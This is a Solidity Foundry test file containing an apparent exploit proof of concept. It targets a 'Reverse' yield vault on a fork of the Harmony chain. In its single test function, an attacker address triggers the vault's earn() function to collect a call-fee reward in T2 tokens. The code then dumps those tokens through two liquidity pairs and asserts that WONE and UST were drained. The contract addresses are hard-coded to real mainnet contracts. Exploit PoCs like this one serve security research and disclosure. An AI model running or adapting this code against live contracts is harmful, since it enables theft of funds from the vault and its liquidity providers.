// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender, address txOrigin) external;
    function txGasPrice(uint256 newGasPrice) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IReverseVault {
    function earn() external;
    function token() external view returns (address);
    function treasury() external view returns (address);
    function totalShares() external view returns (uint256);
    function balanceOf() external view returns (uint256);
}

interface IJewelPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract ReversePoC {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PINNED_BLOCK = 93_624_315;
    address constant VAULT = 0x9a50FBc4914D920Dc54aF3B4AD4Ee38F7F72b9Ae;
    address constant T2 = 0x5A24E33c1F3AC55B96F818D40d0ad97F71b42658;
    address constant WONE = 0xcF664087a5bB0237a0BAd6742852ec6c8d69A27a;
    address constant UST = 0x224e64ec1BDce3870a6a6c777eDd450454068FEC;
    address constant PAIR_T2_WONE = 0x006d392B015D154F6580f68d659f803F0D22BcEE;
    address constant PAIR_UST_T2 = 0x513568F49e384811d7cf7E6de4DAa4dDC3c4a779;
    address constant ATTACKER = address(0xBEEF);

    event log_named_uint(string key, uint256 val);

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 997;
        return (amountInWithFee * reserveOut) / (reserveIn * 1000 + amountInWithFee);
    }

    function setUp() public {
        vm.createSelectFork("https://api.harmony.one", PINNED_BLOCK);
        vm.deal(ATTACKER, 1 ether);
        vm.txGasPrice(100_000_000_000);
    }

    function test_Exploit_VaultEarn_CallFee_ThenDumpT2() public {
        IERC20 t2 = IERC20(T2);
        IERC20 wone = IERC20(WONE);
        IERC20 ust = IERC20(UST);
        IReverseVault vault = IReverseVault(VAULT);
        uint256 vaultBalanceBefore = vault.balanceOf();
        uint256 t2Before = t2.balanceOf(ATTACKER);
        uint256 woneBefore = wone.balanceOf(ATTACKER);
        uint256 ustBefore = ust.balanceOf(ATTACKER);
        uint256 g0 = gasleft();
        vm.prank(ATTACKER, ATTACKER);
        vault.earn();
        uint256 t2AfterEarn = t2.balanceOf(ATTACKER);
        {
            (uint112 r0, uint112 r1, ) = IJewelPair(PAIR_T2_WONE).getReserves();
            require(IJewelPair(PAIR_T2_WONE).token0() == T2 && IJewelPair(PAIR_T2_WONE).token1() == WONE, "pair order");
            uint256 amountIn = t2AfterEarn > 1000e18 ? t2AfterEarn - 1000e18 : t2AfterEarn;
            uint256 out = getAmountOut(amountIn, uint256(r0), uint256(r1));
            if (out > 0) out -= 1;
            require(out > 0 && out < r1, "bad out");
            vm.prank(ATTACKER, ATTACKER);
            t2.transfer(PAIR_T2_WONE, amountIn);
            vm.prank(ATTACKER, ATTACKER);
            IJewelPair(PAIR_T2_WONE).swap(0, out, ATTACKER, "");
        }
        {
            uint256 rem = t2.balanceOf(ATTACKER);
            (uint112 r0, uint112 r1, ) = IJewelPair(PAIR_UST_T2).getReserves();
            require(IJewelPair(PAIR_UST_T2).token0() == UST && IJewelPair(PAIR_UST_T2).token1() == T2, "pair order 2");
            uint256 out = getAmountOut(rem, uint256(r1), uint256(r0));
            if (out > 0) out -= 1;
            require(out > 0 && out < r0, "bad out 2");
            vm.prank(ATTACKER, ATTACKER);
            t2.transfer(PAIR_UST_T2, rem);
            vm.prank(ATTACKER, ATTACKER);
            IJewelPair(PAIR_UST_T2).swap(out, 0, ATTACKER, "");
        }
        uint256 woneGain = wone.balanceOf(ATTACKER) - woneBefore;
        uint256 ustGain = ust.balanceOf(ATTACKER) - ustBefore;
        uint256 t2Gain = t2AfterEarn - t2Before;
        emit log_named_uint("vault_balance_before", vaultBalanceBefore);
        emit log_named_uint("t2_callfee_gain", t2Gain);
        emit log_named_uint("wone_gain", woneGain);
        emit log_named_uint("ust_gain", ustGain);
        emit log_named_uint("exploit_gas", g0 - gasleft());
        require(woneGain > 90e18, "did not drain WONE");
        require(ustGain > 1e18, "did not drain UST");
    }
}
